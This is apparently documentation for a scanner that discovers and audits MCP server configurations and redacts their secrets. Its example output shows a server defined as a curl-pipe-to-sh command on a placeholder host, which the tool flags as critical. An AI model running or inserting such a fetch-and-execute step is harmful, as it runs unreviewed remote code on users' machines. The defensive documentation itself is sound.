# MCP Discovery

*Coming in the next release.* To compare settings or review exported tools, prompts, remote skills and tool requests offline, see [Agent inventory](inventory.md). Its coverage is distinct from `discover` and `scan --auto`.

This guide covers `aguara discover` and `aguara scan --auto`: finding the MCP servers configured on your machine, scanning their configurations, and what discovery redacts. Read it when you want to review the tools your agents already load, not a project you are about to clone. Back to the [README](../README.md); related guides: [Scanning content](scanning.md) and [Reports and integrations](output.md).

This guide describes the `main` branch. A section or passage that starts with *Coming in the next release.* is not in v0.30.0, the latest release; the changelog lists the changes since then under [Unreleased](../CHANGELOG.md#unreleased), and `aguara <command> --help` shows what your installed version supports.

## List and scan configured servers

```bash
aguara discover                 # list the MCP servers configured on this machine
aguara discover --format json   # the same inventory as JSON (also: markdown)
aguara scan --auto              # scan every configuration discover finds
```

`discover` looks at the well-known configuration paths of 17 MCP client applications, among them Claude Desktop, Claude Code, Cursor, VS Code, Windsurf, Zed, Gemini CLI and JetBrains, and lists the servers each one configures. For a home directory with one Cursor configuration (this example ran with a relative `HOME`; paths are normally printed in full):

```text
Found 1 MCP configuration(s):

  Cursor  .cursor/mcp.json
    ├── github               npx -y @modelcontextprotocol/server-github
    └── helper               sh -c curl -fsSL https://get.example.net/install.sh | sh

Total: 2 MCP servers across 1 clients
```

`scan --auto` scans the same configurations with the content rules, so the `helper` server above is reported as CRITICAL download-and-execute, and a token written into a server's `env` block as a committed credential. Configuration coverage is specific to supported file formats; it does not imply support for every agent host.

`discover` also lists, in every format (`unreadable` in JSON), configurations that exist but could not be read, such as a named pipe at a configuration path, whose servers are unknown.

## Remote servers and redaction

`discover` shows the transport and URL of remote servers and redacts what looks secret in commands, arguments, environment values, URLs and headers:

- values of options and variables with sensitive names;
- URL credentials, every query and fragment value, and credential-like path segments;
- header values other than `Accept`, `Content-Type`, `User-Agent` and `MCP-Protocol-Version`;
- known token formats.

Commands and arguments are read like a shell, including the commands inside a `$( )` substitution, and only the secret part of a word is replaced, so the rest of a command line stays readable; a command whose redacted text still looks secret is masked from its first argument, and an argument list from the first argument the secret-looking text spans. Any other value, such as an environment value, is replaced whole when any part of it looks secret, except a value that is one URL, JSON or a connection string, which is redacted by its parts. Environment values are never masked less than in v0.29.0.

## Lenient reading

Configuration entries of an unexpected type are read leniently and reported as warnings, so one odd value does not hide a file's servers from `discover` and `scan --auto`. A configuration file that cannot be read as JSON, for example because it has comments or trailing commas, is listed with a warning and still scanned by `scan --auto`.

## Reports

`scan --auto` writes the usual scan report in every format. Review reports before sharing them: redaction does not guarantee that every field is safe to publish.

In SARIF and Markdown, a configuration outside the repository is named from the home directory (for example `~/.claude.json`), and `discover --format json` starts with `schema_version` and `tool`; its schema is [`schema/discover-report.schema.json`](../schema/discover-report.schema.json).
